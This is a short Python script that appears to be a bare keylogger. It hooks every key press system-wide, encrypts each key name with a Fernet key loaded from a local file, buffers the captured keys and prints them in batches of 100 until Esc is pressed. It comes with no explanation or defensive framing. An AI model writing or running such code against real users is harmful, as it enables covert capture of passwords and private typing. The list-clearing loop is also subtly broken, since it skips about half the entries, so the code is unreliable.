import keyboard
import pynput
import threading
from cryptography.fernet import Fernet

def load():
    namafile = "long.key"
    with open(namafile,"rb") as file:
        data = file.read()
    return data
data = []
def key(e):
    key = e.name
    akey = load()
    ckey = Fernet(akey)
    ens = ckey.encrypt(key.encode())
    data.append(ens)
    if len(data) >= 100:
        print(data)
        for i in data:
            data.remove(i)
       
def main():
    keyboard.on_press(key)
    keyboard.wait('esc')

if __name__ == "__main__":
    main()